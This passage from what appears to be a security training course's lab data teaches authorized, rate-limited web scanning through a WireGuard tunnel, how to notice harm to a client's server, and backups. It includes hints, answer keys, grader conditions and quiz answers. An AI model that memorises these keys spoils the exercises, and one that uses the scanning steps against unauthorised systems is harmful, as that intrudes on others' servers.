tunnel <code>northpier</code>"},{id:"way",title:"Trust is good. Ask the system which way it takes to `198.51.100.80`, with `ip route get`. Over which device do the packets still go?",type:"answer_submitted",prompt:"Device",accept:["eth0"],see:{t:"The right address",id:"s-the-right-address"},near:[{k:"ans",v:"northpier",html:"That is what you would like to see. Read the output once more."},{k:"ans",v:"10.30.2.1",html:"That is the router. The device stands after <code>dev</code>."}],hints:["<code>ip route get ADDRESS</code> shows the way to one address.","<code>ip route get 198.51.100.80</code>, and look at the word after <code>dev</code>.","It says <strong>eth0</strong>. The packets still leave over your line at home."],learnHtml:"The tunnel is on. Does that mean that your packets go through it? Do not believe it, ask the system.",answer:{v:"eth0"},titleHtml:"Trust is good. Ask the system which way it takes to <code>198.51.100.80</code>, with <code>ip route get</code>. Over which device do the packets still go?"},{id:"fix",title:"The tunnel exists, but the client does not go through it. Repair `AllowedIPs` in `/etc/wireguard/northpier.conf`, and start the tunnel again",type:"simulated_state",condition:"goesvia(stage.northpier.example, 198.51.100.40) && goesvia(shop.northpier.example, 198.51.100.40)",see:{t:"The right address",id:"s-the-right-address"},near:[{k:"if",cond:"wgdown(northpier)",html:"The tunnel is off. Start it: <code>sudo wg-quick up northpier</code>."},{k:"if",cond:"wgup(northpier) && goesvia(stage.northpier.example, 198.51.100.40)",html:"The test system goes through. The shop, 198.51.100.81, does not yet."},{k:"if",cond:"has(/etc/wireguard/northpier.conf, /0\\.0\\.0\\.0\\/0/)",html:"The file is right. The running tunnel does not know it yet: switch it off and on."}],hints:["<code>sudo cat /etc/wireguard/northpier.conf</code>, and look at the last lines.","Change it with <code>sudo nano</code>, or with <code>sed</code>. The tunnel reads the file only when it starts, so switch it off and on.","<code>sudo sed -i &#39;s#^AllowedIPs.*#AllowedIPs = 0.0.0.0/0#&#39; /etc/wireguard/northpier.conf</code>, then <code>sudo wg-quick down northpier</code>, then <code>sudo wg-quick up northpier</code>"],learnHtml:"<code>AllowedIPs</code> decides which addresses go into the tunnel. At the moment, it is only the network of your firm. With <code>0.0.0.0/0</code>, everything goes in.",answer:{cmds:["sudo sed -i 's#^AllowedIPs.*#AllowedIPs = 0.0.0.0/0#' /etc/wireguard/northpier.conf","sudo wg-quick down northpier","sudo wg-quick up northpier"]},titleHtml:"The tunnel exists, but the client does not go through it. Repair <code>AllowedIPs</code> in <code>/etc/wireguard/northpier.conf</code>, and start the tunnel again"},{id:"pre",title:"Write `preflight.sh`: it must fail when your address is not `198.51.100.40`. Prove it with the tunnel off and with the tunnel on",type:"simulated_state",condition:"exitLike(bad, /^(bash |sh |\\.\\/|~\\/|\\/)\\S*preflight\\.sh/) && exitLike(0, /^(bash |sh |\\.\\/|~\\/|\\/)\\S*preflight\\.sh/) && has(/home/learner/northpier/preflight.sh, /198\\.51\\.100\\.40/) && goesvia(stage.northpier.example, 198.51.100.40)",see:{t:"Before every start",id:"s-before-every-start"},near:[{k:"if",cond:"exitLike(bad, /preflight\\.sh/) && !exitLike(0, /^(bash |sh |\\.\\/).*preflight\\.sh/) && goesvia(stage.northpier.example, 198.51.100.40) && !goesvia(192.0.2.80, 198.51.100.40)",html:"The client is reached through the tunnel, but the page that shows your address is not. With <code>AllowedIPs = 0.0.0.0/0</code>, everything goes the same way."},{k:"if",cond:"exitLike(0, /^(bash |sh |\\.\\/).*preflight\\.sh/) && !exitLike(bad, /^(bash |sh |\\.\\/).*preflight\\.sh/)",html:"It says ok with the tunnel. Now switch the tunnel off and run it again. It must end with <code>exit 1</code>."},{k:"if",cond:"exitLike(bad, /^(bash |sh |\\.\\/).*preflight\\.sh/) && wgdown(northpier)",html:"Without the tunnel it stops you. Now switch the tunnel on, and run it again."}],hints:["The lesson has the script. Write it with <code>nano preflight.sh</code>, and start it with <code>bash preflight.sh</code>.","For the first test, <code>sudo wg-quick down northpier</code>. For the second one, <code>up</code> again.","Down, <code>bash preflight.sh</code>, up, <code>bash preflight.sh</code>. The first time it has to say STOP, the second time ok."],learnHtml:"This script asks the world for your address and compares. It is only useful if it can also say no. So test both cases: without the tunnel, it must fail.",answer:{cmds:[`printf '#!/bin/bash\\nwant=198.51.100.40\\nhave=$(curl -s https://ip.saltmarsh.example)\\nif [ "$have" != "$want" ]; then\\n  echo "STOP: your address is $have, not $want" >&2\\n  exit 1\\nfi\\necho "address ok: $have"\\n' > preflight.sh`,"sudo wg-quick down northpier","bash preflight.sh","sudo wg-quick up northpier","bash preflight.sh"]},titleHtml:"Write <code>preflight.sh</code>: it must fail when your address is not <code>198.51.100.40</code>. Prove it with the tunnel off and with the tunnel on"},{id:"base",title:"Before you begin, look at the monitoring of the client in **Gauge**. What is the normal answer time, in ms?",type:"answer_submitted",prompt:"Milliseconds",accept:["38","38 ms"],see:{t:"Does it hurt?",id:"s-does-it-hurt"},near:[],hints:["Open <strong>Gauge</strong>. Nothing is running yet.","Each system shows three numbers. The one in the middle is the answer time.","It is <strong>38</strong> ms."],learnHtml:"If you do not know how it was before, you cannot say later whether you have changed something. The client has opened his monitoring for you.",answer:{v:"38"},titleHtml:"Before you begin, look at the monitoring of the client in <strong>Gauge</strong>. What is the normal answer time, in ms?"},{id:"calm",title:"Scan `stage.northpier.example` with `tidescan` and `words.txt`: not faster than the rules allow, and with a User-Agent that says who you are",type:"simulated_state",condition:"calmscan(stage.northpier.example, 300, 30) && hitLike(stage.northpier.example, /GET \\S+ \\d+ .*[Ss]altmarsh/) && healthy32(stage.northpier.example)",see:{t:"Speed",id:"s-speed"},near:[{k:"cmd",re:"^tidescan (?!.*(-r|--rate))",fl:"",html:"Without <code>-r</code>, it sends 200 requests in a second. That is nearly seven times what the client allows. Stop it with <code>Ctrl+C</code>."},{k:"cmd",re:"^tidescan .*-r ?(3[1-9]|[4-9]\\d|\\d{3,})",fl:"",html:"That is faster than the 30 in the rules."},{k:"cmd",re:"^tidescan (?!.*(-A|--agent))",fl:"",html:"The log of the client now says only &quot;tidescan&quot;. Tell him who you are, with <code>-A &quot;Saltmarsh test, ...&quot;</code>."},{k:"if",cond:"scan-blocked == 203.0.113.87",html:"You came from your address at home, and the firewall has blocked you. Is the tunnel on?"}],hints:["<code>tidescan</code> needs <code>-w</code> for the list and <code>-r</code> for the speed. <code>-A</code> sets the User-Agent.","The User-Agent needs the word Saltmarsh, and it needs quotation marks because of the spaces.","<code>tidescan -r 20 -w words.txt -A &quot;Saltmarsh test, learner@saltmarsh.example&quot; -o logs/stage.txt https://stage.northpier.example/</code>"],learnHtml:"Now the first requests. Below the limit, and with a name on them, so that everybody who reads the log knows who it is.",answer:{cmds:['tidescan -r 20 -w words.txt -A "Saltmarsh test, learner@saltmarsh.example" -o logs/stage.txt https://stage.northpier.example/']},titleHtml:"Scan <code>stage.northpier.example</code> with <code>tidescan</code> and <code>words.txt</code>: not faster than the rules allow, and with a User-Agent that says who you are"},{id:"found",title:"Two pages answered with 403: they exist, and you may not see them. One is `/office`. What is the other one?",type:"answer_submitted",prompt:"Path",accept:["/backup","backup"],see:{t:"Speed",id:"s-speed"},near:[{k:"ans",v:"/login",html:"That one answered with 200, so everybody may see it."}],hints:["Look at the lines that begin with 403, on the screen or in <code>logs/stage.txt</code>.","<code>grep ^403 logs/stage.txt</code>","<code>/office</code> and <strong>/backup</strong>. You write that down. Nobody has asked you to break in there."],learnHtml:"200 means that everybody may see the page. 404 means that it does not exist. 403 is in between, and it is interesting: it exists, but not for you.",answer:{v:"/backup"},titleHtml:"Two pages answered with 403: they exist, and you may not see them. One is <code>/office</code>. What is the other one?"},{id:"shop",title:"Now the shop, with 20 requests in a second. Keep **Gauge** open. As soon as errors appear, stop the scan with `Ctrl+C`",type:"simulated_state",condition:"scan-stopped ~ /^shop\\.northpier/",see:{t:"Does it hurt?",id:"s-does-it-hurt"},near:[{k:"if",cond:"scan-done ~ /^shop\\S* 20/",html:"It ran to the end, and the shop had errors all the time. Do it again, and stop it as soon as you see the first errors."},{k:"if",cond:"target-down ~ /shop/",html:"The shop is down. In Gauge you can ask the client to start it again. This is what you want to avoid."}],hints:["Start the scan with <code>-r 20</code>. After a few seconds, Gauge shows errors.","Do not wait to see how it goes on. Click into the terminal and press <code>Ctrl+C</code>. On a phone, there is a button for it.","<code>tidescan -r 20 -w words.txt -A &quot;Saltmarsh test, learner@saltmarsh.example&quot; https://shop.northpier.example/</code>, and then <code>Ctrl+C</code>"],learnHtml:"The shop runs on an old, small server. 20 requests in a second are allowed by the rules, but nobody has asked the server. Put Gauge next to the terminal and watch.",answer:{steps:["<code>tidescan -r 20 -w words.txt -A &quot;Saltmarsh test, learner@saltmarsh.example&quot; https://shop.northpier.example/</code>, and then <code>Ctrl+C</code>"]},titleHtml:"Now the shop, with 20 requests in a second. Keep <strong>Gauge</strong> open. As soon as errors appear, stop the scan with <code>Ctrl+C</code>"},{id:"gentle",title:'The rules say "less if the server suffers". Find a speed that the shop can bear, and scan it to the end without errors',type:"simulated_state",condition:"calmscan(shop.northpier.example, 300, 14) && healthy32(shop.northpier.example)",see:{t:"Speed",id:"s-speed"},near:[{k:"cmd",re:"tidescan .*-r ?(1[5-9]|2\\d|30).*shop",fl:"",html:"That was too fast before, and it is too fast now. Try 5."}],hints:["Take a third of the speed: 5 requests in a second. It takes longer, and nobody notices anything.","If the shop is down, wait a moment, or press the button in Gauge.","<code>tidescan -r 5 -w words.txt -A &quot;Saltmarsh test, learner@saltmarsh.example&quot; -o logs/shop.txt https://shop.northpier.example/</code>"],learnHtml:"&quot;Less if the server suffers&quot;, say the rules. It bore about 14 in a second. Stay clearly below that, because real customers use it as well.",answer:{cmds:['tidescan -r 5 -w words.txt -A "Saltmarsh test, learner@saltmarsh.example" -o logs/shop.txt https://shop.northpier.example/']},titleHtml:"The rules say &quot;less if the server suffers&quot;. Find a speed that the shop can bear, and scan it to the end without errors"},{id:"tell",title:"Tell the client about the errors. Write `message.txt`: with the time in UTC, the name of the shop, your source address, and what you have changed",type:"simulated_state",condition:"has(/home/learner/northpier/message.txt, /\\d\\d:\\d\\d(:\\d\\d)? ?UTC/) && has(/home/learner/northpier/message.txt, /shop\\.northpier/) && has(/home/learner/northpier/message.txt, /198\\.51\\.100\\.40/) && has(/home/learner/northpier/message.txt, /\\b([1-9]|1[0-4]) ?(requests|per|\\/)/i)",see:{t:"When the way changes under your feet",id:"s-when-the-way-changes-under-your-feet"},near:[{k:"if",cond:"exists(/home/learner/northpier/message.txt) && !has(/home/learner/northpier/message.txt, /UTC/)",html:"When was it? Write the time, with UTC."},{k:"if",cond:"exists(/home/learner/northpier/message.txt) && !has(/home/learner/northpier/message.txt, /198\\.51\\.100\\.40/)",html:"From which address? The client needs it to find you in his log."},{k:"if",cond:"exists(/home/learner/northpier/message.txt) && !has(/home/learner/northpier/message.txt, /shop\\.northpier/)",html:"Which system was it? Write the full name."},{k:"if",cond:"exists(/home/learner/northpier/message.txt)",html:"What have you changed? Write the new speed, for example &quot;5 requests per second&quot;."}],hints:["What has to be in it: time in UTC, <code>shop.northpier.example</code>, your address 198.51.100.40, what happened, and the new speed.","<code>date -u</code> gives the time.","For example: <code>echo &quot;$(date -u +%H:%M) UTC: our scan from 198.51.100.40 caused errors on shop.northpier.example. We stopped it and go on with 5 requests per second. Learner, Saltmarsh, 07700 900 180&quot; &gt; message.txt</code>"],learnHtml:"In real life you would have called already. The message is for the files, and for the people who look into the logs tomorrow. It says plainly that it was you.",answer:{cmds:['echo "$(date -u +%H:%M) UTC: our scan from 198.51.100.40 caused errors on shop.northpier.example. We stopped it and go on with 5 requests per second. Learner, Saltmarsh, 07700 900 180" > message.txt']},titleHtml:"Tell the client about the errors. Write <code>message.txt</code>: with the time in UTC, the name of the shop, your source address, and what you have changed"},{id:"stop",title:"**Case Desk**: seven moments on your side of the line. Go on, or stop?",type:"simulated_state",condition:"deck(stop)",see:{t:"When the way changes under your feet",id:"s-when-the-way-changes-under-your-feet"},near:[{k:"if",cond:"deck.stop == no",html:"Some decisions need another look. The reason stands on the card."}],hints:["Open the <strong>Case Desk</strong>. Is the reason on your side, so that you can repair it? Or was somebody else hit?","As long as you cannot be sure of address, speed or view, the scan stands still.","Go on: the forgotten User-Agent, and the answers that are a little slower. Helen: the 40 requests to a wrong address. Repair first: all others."],learnHtml:"In module 25, you decided what to do when the client is in trouble. These seven moments happen on your own side, and the client does not see them.",answer:{steps:["Go on: the forgotten User-Agent, and the answers that are a little slower.","Helen: the 40 requests to a wrong address.","Repair first: all others."]},titleHtml:"<strong>Case Desk</strong>: seven moments on your side of the line. Go on, or stop?"},{id:"down",title:"The day is over. Switch the tunnel off",type:"simulated_state",after:"gentle",condition:"wgdown(northpier)",see:{t:"Afterwards",id:"s-afterwards"},near:[],hints:["The opposite of <code>up</code>.","<code>sudo wg-quick down northpier</code>"],learnHtml:"Everything that you do now would still run through your firm, and it would look like a test. Close the tunnel when the work is done.",answer:{cmds:["sudo wg-quick down northpier"]},titleHtml:"The day is over. Switch the tunnel off"}],flags:[],quiz:[{id:"q1",prompt:"Why does the client need to know your source address before the test?",options:["He needs it for the bill","He wants to be sure that you work from the office and not from home","Without it, the VPN cannot be encrypted","He can let it in, and tell your traffic from a real attack"],correct:3,explanation:"On the day of the test, a real attacker may come as well. If your traffic has one known address, nobody has to guess.",promptHtml:"Why does the client need to know your source address before the test?",optionsHtml:["He needs it for the bill","He wants to be sure that you work from the office and not from home","Without it, the VPN cannot be encrypted","He can let it in, and tell your traffic from a real attack"],explHtml:"On the day of the test, a real attacker may come as well. If your traffic has one known address, nobody has to guess."},{id:"q2",prompt:"The tunnel is up, and still your packets go out through `eth0`. What is the most likely reason?",options:["WireGuard works only at night","The password of the tunnel is wrong, so WireGuard uses the other way out","The address of the client is not covered by `AllowedIPs`"],correct:2,explanation:"`AllowedIPs` is also the list of ways: only these addresses go into the tunnel. A test of the source address shows it at once.",promptHtml:"The tunnel is up, and still your packets go out through <code>eth0</code>. What is the most likely reason?",optionsHtml:["WireGuard works only at night","The password of the tunnel is wrong, so WireGuard uses the other way out","The address of the client is not covered by <code>AllowedIPs</code>"],explHtml:"<code>AllowedIPs</code> is also the list of ways: only these addresses go into the tunnel. A test of the source address shows it at once."},{id:"q3",prompt:"The rules allow 30 requests in a second, and the server gives errors at 20. What counts?",options:["Your schedule, since the scan has to be finished today","The server: slow down, tell the client, and write it down","The rules: they are signed, so the client has accepted the errors as well"],correct:1,explanation:"An agreed limit is the highest speed, not a right to do harm. No finding is worth a system that is down.",promptHtml:"The rules allow 30 requests in a second, and the server gives errors at 20. What counts?",optionsHtml:["Your schedule, since the scan has to be finished today","The server: slow down, tell the client, and write it down","The rules: they are signed, so the client has accepted the errors as well"],explHtml:"An agreed limit is the highest speed, not a right to do harm. No finding is worth a system that is down."},{id:"q4",prompt:"What belongs into the User-Agent of your tools?",options:["Nothing, because it is only for browsers","Who you are, and how to reach you","The name of a normal browser, so that nobody notices"],correct:1,explanation:"Then the people who read the log know whom to call. Only if the client wants to test whether you are noticed, it is different, and then that stands in the rules.",promptHtml:"What belongs into the User-Agent of your tools?",optionsHtml:["Nothing, because it is only for browsers","Who you are, and how to reach you","The name of a normal browser, so that nobody notices"],explHtml:"Then the people who read the log know whom to call. Only if the client wants to test whether you are noticed, it is different, and then that stands in the rules."},{id:"q5",prompt:"What do you do first when you notice that something may be broken?",options:["Find out if it was really you","Start the server again","Write the report","Stop your tools"],correct:3,explanation:"Stop, look, call, write down. In this order. You can still find out the reason afterwards.",promptHtml:"What do you do first when you notice that something may be broken?",optionsHtml:["Find out if it was really you","Start the server again","Write the report","Stop your tools"],explHtml:"Stop, look, call, write down. In this order. You can still find out the reason afterwards."}],groups:[{title:"The way out",checks:["rate","home","up","way","fix","pre"]},{title:"The first scan",checks:["base","calm","found"]},{title:"When it hurts",checks:["shop","gentle","tell","stop","down"]}],walk:`<ol>
<li>The limit in <code>rules.txt</code>.</li>
<li><code>curl -s https://ip.saltmarsh.example</code>.</li>
<li><code>sudo wg-quick up northpier</code>.</li>
<li><code>ip route get 198.51.100.80</code>.</li>
<li><code>AllowedIPs = 0.0.0.0/0</code>, tunnel off and on.</li>
<li><code>preflight.sh</code>: once without and once with the tunnel.</li>
<li>Gauge: the normal answer time.</li>
<li><code>tidescan</code> with <code>-r</code> and <code>-A</code>.</li>
<li>Read the lines with 403.</li>
<li>The shop at 20 in a second, and <code>Ctrl+C</code>.</li>
<li>The shop again, slowly.</li>
<li>The message.</li>
<li>Case Desk: seven moments on your side of the line.</li>
<li><code>sudo wg-quick down northpier</code>.</li>
</ol>
`,lessonHtml:`<p>You have the permission, the tools and the list. Now you are about to touch the systems of somebody else, while real people work with them. What separates a good tester from a dangerous one at this moment is not knowledge about attacks. It is care: come from the right address, knock gently, look if it hurts, and say what you are doing.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to send your traffic through a tunnel, and prove that it really goes there</li>
<li>How to choose and hold a speed</li>
<li>How to see that a target suffers, and what to do in the first minute</li>
<li>What the client needs to hear from you</li>
</ul>
<h2 id="s-the-right-address">The right address</h2>
<p>The client opens his firewall for <strong>one</strong> source address, usually the one of your firm. That has two advantages: nobody else gets in, and everything that comes from this address in the logs is you. So you go through a <strong>VPN</strong> first.</p>
<p><strong>WireGuard</strong> is a small, fast VPN. Its settings stand in one file, for example <code>/etc/wireguard/northpier.conf</code>:</p>
<pre><code>[Interface]
PrivateKey = ...
Address = 10.66.0.7/32

[Peer]
PublicKey = ...
Endpoint = 198.51.100.40:51820
AllowedIPs = 0.0.0.0/0
</code></pre>
<pre><code class="language-bash">sudo wg-quick up northpier      # tunnel on
sudo wg show                    # does it work? Look at &quot;latest handshake&quot;
sudo wg-quick down northpier    # tunnel off
</code></pre>
<p><code>AllowedIPs</code> has a double meaning, and that is the classic trap. It says which addresses <strong>go into the tunnel</strong>. If only the network of your firm stands there, then only traffic for your firm goes through. Everything else leaves over your line at home, although the tunnel is &quot;on&quot;. That is called a <strong>split tunnel</strong>. For a test, <code>0.0.0.0/0</code> is the safe choice: everything goes in. But that is only IPv4. If your line has IPv6 as well, write <code>AllowedIPs = 0.0.0.0/0, ::/0</code>, and test with <code>curl -6</code> too. Otherwise, a target with an IPv6 address is reached around the tunnel.</p>
<p>Never trust the word &quot;connected&quot;. Ask:</p>
<pre><code class="language-bash">curl -s https://ip.saltmarsh.example     # which address does the world see?
ip route get 198.51.100.80               # over which device do packets go there?
</code></pre>
<h2 id="s-before-every-start">Before every start</h2>
<p>Pilots have a checklist, and so do you. Let a script check what a script can check, and stop if anything is wrong:</p>
<pre><code class="language-bash">#!/bin/bash
want=198.51.100.40
have=$(curl -s https://ip.saltmarsh.example)
if [ &quot;$have&quot; != &quot;$want&quot; ]; then
  echo &quot;STOP: your address is $have, not $want&quot; &gt;&amp;2
  exit 1
fi
echo &quot;address ok: $have&quot;
</code></pre>
<p>You could add the scope (lab 1), the time window and the dates of the permission. And if the tunnel breaks in the middle of a scan? A <strong>kill switch</strong> is a rule of the firewall that lets nothing out except through the tunnel. The manual of <code>wg-quick</code> shows one.</p>
<h2 id="s-speed">Speed</h2>
<p>A tool without a limit takes what it can get. <code>tidescan</code> sends 200 requests in a second if you say nothing. A small server can be on its knees in five seconds.</p>
<ul>
<li>Read the limit in the rules of the test. It is a <strong>maximum</strong>, not a goal.</li>
<li>Begin far below, watch, and go up in steps.</li>
<li>Every tool has an option for it: <code>-r</code>, <code>--rate</code>, <code>--delay</code>, <code>-T2</code> in nmap.</li>
<li>Two tools at the same time add up.</li>
</ul>
<pre><code class="language-bash">tidescan -r 10 -w words.txt -A &quot;Saltmarsh test, learner@saltmarsh.example&quot; https://stage.northpier.example/
</code></pre>
<p><code>-A</code> sets the <strong>User-Agent</strong>, the name with which a program introduces itself. Say who you are and how to reach you. Whoever sees strange lines in his log at night can then call you instead of the police.</p>
<h2 id="s-does-it-hurt">Does it hurt?</h2>
<p>Before the first request, look at the normal state: answer time, errors. Then look again while you work.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Sign</th>
<th>Meaning</th>
<th>What to do</th>
</tr>
</thead>
<tbody><tr>
<td>Answer time rises a little</td>
<td>the server works</td>
<td>go on, watch</td>
</tr>
<tr>
<td>Answer time doubles and more</td>
<td>you are near the limit</td>
<td>slower</td>
</tr>
<tr>
<td>5xx errors, time-outs</td>
<td>something breaks</td>
<td><strong>stop</strong></td>
</tr>
<tr>
<td>A service is down</td>
<td>an incident</td>
<td>stop, call</td>
</tr>
</tbody></table></div>
<p>If you have no access to the monitoring of the client, measure yourself. <code>curl -o /dev/null -s -w &#39;%{time_total}\\n&#39; URL</code> prints the time of one request.</p>
<h2 id="s-when-the-way-changes-under-your-feet">When the way changes under your feet</h2>
<p>The first minute after a mistake is in module 25, lab 9: stop, look, call, write down. This lab adds what happens on <strong>your</strong> side of the line, where the client sees nothing yet:</p>
<ul>
<li><strong>The tunnel drops.</strong> Without a kill switch, the tool goes on over your line at home. Stop, bring the tunnel up, run <code>preflight.sh</code>, then continue. The requests from the wrong address belong into the log.</li>
<li><strong>Two people, one target.</strong> Your 10 requests and the 25 of a colleague are 35. Agree on who scans what, and when.</li>
<li><strong>You cannot see the monitoring any more.</strong> Then you measure yourself, or you wait. Never scan faster than you can see.</li>
<li><strong>You forgot to say who you are.</strong> Correct it at once, and tell the client which lines in his log are yours.</li>
</ul>
<p>A good message has: the time in UTC, the system, your source address, what happened, what you have changed, and how to reach you.</p>
<h2 id="s-afterwards">Afterwards</h2>
<ul>
<li>Remove what you have created: files, accounts, tasks. Give the client a list of it.</li>
<li>Keep the log. Use <code>-o</code> or <code>script</code>, as in lab 6.</li>
<li>Switch the tunnel off, so that your private evening does not run through your firm.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.wireguard.com/quickstart/" target="_blank" rel="noopener noreferrer">WireGuard: Quick Start</a></li>
<li><a href="https://man7.org/linux/man-pages/man8/wg-quick.8.html" target="_blank" rel="noopener noreferrer">wg-quick(8), with an example of a kill switch</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/115/final" target="_blank" rel="noopener noreferrer">NIST SP 800-115, chapter 7: Security Assessment Execution</a></li>
<li><a href="https://nmap.org/book/man-performance.html" target="_blank" rel="noopener noreferrer">Nmap: timing and performance</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"14-rebuild",title:"Backups and rebuilding",summary:"Make encrypted backups in two places, find one that has rotted in silence, prove that you can restore, and turn an empty computer into yours with a script.",track:"core",difficulty:"intermediate",estimated_minutes:65,tags:["backup","restic","3-2-1","restore test","dotfiles","automation","idempotent"],objectives:["Decide what is saved and what is built again","Make encrypted backups in two places","Test a backup down to the last byte","Write a script that sets up a new computer and may run twice"],standards:{nist:["SP 800-34r1","SP 800-209"],cis:["Control 11"],mitre_attack:["T1490"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner",apps:["terminal","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"Imagine your laptop falls into the harbour this evening. When can you work again: tomorrow morning, or in two weeks? Please find out before it happens. There is an empty computer called fresh01 for you to practise on.",icon:"casedesk"},crypto:{make:[{gpgkey:"@me",uid:"Learner <learner@saltmarsh.example>",ago:60}]},remotes:{vault01:{ip:"10.30.2.61",files:[{path:"/srv/backup",dir:!0}]},fresh01:{ip:"10.30.2.90",world:{missing:["tmux","restic"]},pkgs:{tmux:{st:"un",ver:"3.4-1ubuntu0.1",d:"terminal multiplexer",files:["/usr/bin/tmux"],kb:464},restic:{st:"un",ver:"0.16.4-2ubuntu0.1",d:"backup program with multiple revisions",files:["/usr/bin/restic"],kb:7300},exiftool:{st:"un",ver:"12.76+dfsg-1",d:"read and write meta information",kb:3e3},"libimage-exiftool-perl":{st:"un",ver:"12.76+dfsg-1",d:"read and write meta information",files:["/usr/bin/exiftool"],kb:3e3},openssl:{ver:"3.0.13-0ubuntu3.6",d:"Secure Sockets Layer toolkit",kb:1003}}}},toolbox:{mykey:"@me",pass:{id:"learner@saltmarsh.example",entries:{"backup/restic":"Anchor-Slate-83-Moss","backup/team":"Copper-Tide-19-Quill","backup/old":"Willow-Rope-55-Lamp"}},repos:[{path:"/mnt/usb/old",pass:"Willow-Rope-55-Lamp",host:"kestrel",rot:!0,snaps:[{ago:200,tags:["old"],files:{"/home/learner/engagements/2026-04-tea-and-books/report.md":`# Report for Tea and Books

Three findings, all repaired in May. The long version of this text stands in the archive of the firm, and this file is only the summary for the customer.
`,"/home/learner/engagements/2026-04-tea-and-books/scope.txt":`192.0.2.17
`}}]},{path:"/mnt/usb/team",pass:"Copper-Tide-19-Quill",host:"kestrel",snaps:[{ago:24,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 0
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:23,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 0
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:22,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 1
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:21,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 1
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:20,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 1
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:19,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 1
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:18,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 2
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:17,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 2
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:16,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 2
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:15,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 2
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:14,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 3
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:13,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 3
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:12,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 3
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:11,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 3
`,"/home/learner/team/scope-harbour-museum.txt":`192.0.2.40
192.0.2.41
`}},{ago:10,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 4
`}},{ago:9,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 4
`}},{ago:8,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 4
`}},{ago:7,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 4
`}},{ago:6,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 5
`}},{ago:5,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 5
`}},{ago:4,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 5
`}},{ago:3,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 5
`}},{ago:2,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 6
`}},{ago:1,tags:["team"],files:{"/home/learner/team/templates.md":`# Templates, version 6
`}}]}],decks:[{id:"what",title:"What do you save?",head:"Seven things on your disk",intro:"A backup of everything is big, slow, and full of things that nobody needs. What has to be saved, what can be built again from a list, and what must not be in it?",choices:["Back it up","Build it again from a list","Leave it out"],cards:[{id:"notes",text:"Your notes and the results of a running job.",a:"Back it up",no:"Nobody else has them. If they are gone, days of work are gone.",why:"Encrypted, and deleted together with the data of the client."},{id:"tools",text:"Programs from apt, pipx and Go.",a:"Build it again from a list",no:"A list with names and versions is a few hundred bytes. The programs are gigabytes, and new ones are better than old ones.",why:"`apt.txt` and `pipx.txt` are enough."},{id:"store",text:"The password store and your gpg key.",a:"Back it up",no:"Without them, everything else stays locked, also the backup itself.",why:"And the passphrase of the backup must also exist outside of the store: on paper."},{id:"conf",text:"`.bashrc`, `.tmux.conf`, `.ssh/config`.",a:"Back it up",no:"Years of small improvements. The best place for them is a repository.",why:"In Git, so that every change has a history."},{id:"cache",text:"`~/.cache` with 9 GB.",a:"Leave it out",no:"By definition, programs can make it again. It only makes the backup big, and it holds copies of client data.",why:"`--exclude` it."},{id:"old",text:"The data of a client that you had to delete last month.",a:"Leave it out",no:"Then they would live on in the backup, for years. Deleted means deleted everywhere.",why:"Also remove it from old snapshots, or let them run out."},{id:"vm",text:"The practice targets of your lab.",a:"Build it again from a list",no:"They are downloads, or clones of a golden image. Save the notes about how you built them.",why:"A script and the golden image, as in lab 3."}]}]},files:[{path:"/mnt/usb",dir:!0},{path:"/home/learner/engagements/2026-11-northpier/notes/2026-11-17.md",age:1,content:`13:58 UTC  keel on stage
15:20 UTC  tidescan on stage, 60 requests in a second, too fast
`},{path:"/home/learner/engagements/2026-11-northpier/scope.txt",age:2,content:`198.51.100.80
198.51.100.81
`},{path:"/home/learner/.cache/sheet-viewer/recent-1.tmp",age:1,content:`a copy of something
